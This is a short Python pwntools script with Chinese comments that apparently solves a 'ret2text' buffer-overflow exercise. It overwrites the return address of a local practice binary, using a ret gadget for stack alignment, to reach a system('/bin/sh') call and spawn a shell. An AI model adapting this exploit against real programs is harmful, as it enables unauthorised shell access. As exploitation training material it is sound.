#!/usr/bin/env python3
from pwn import *

context.arch = 'i386'
context.log_level = 'info'

p = process('./ret2text')
p.recvuntil(b'anything?')

# 偏移量
offset = 0x6c  

target = 0x0804863A
ret_gadget = 0x08048426  # 找到的任意一个纯 ret 指令地址

payload = b'A' * offset
payload += p32(ret_gadget) # 先跳到 ret，调整栈对齐
payload += p32(target)     # 再跳到 system("/bin/sh")

p.sendline(payload)
p.interactive()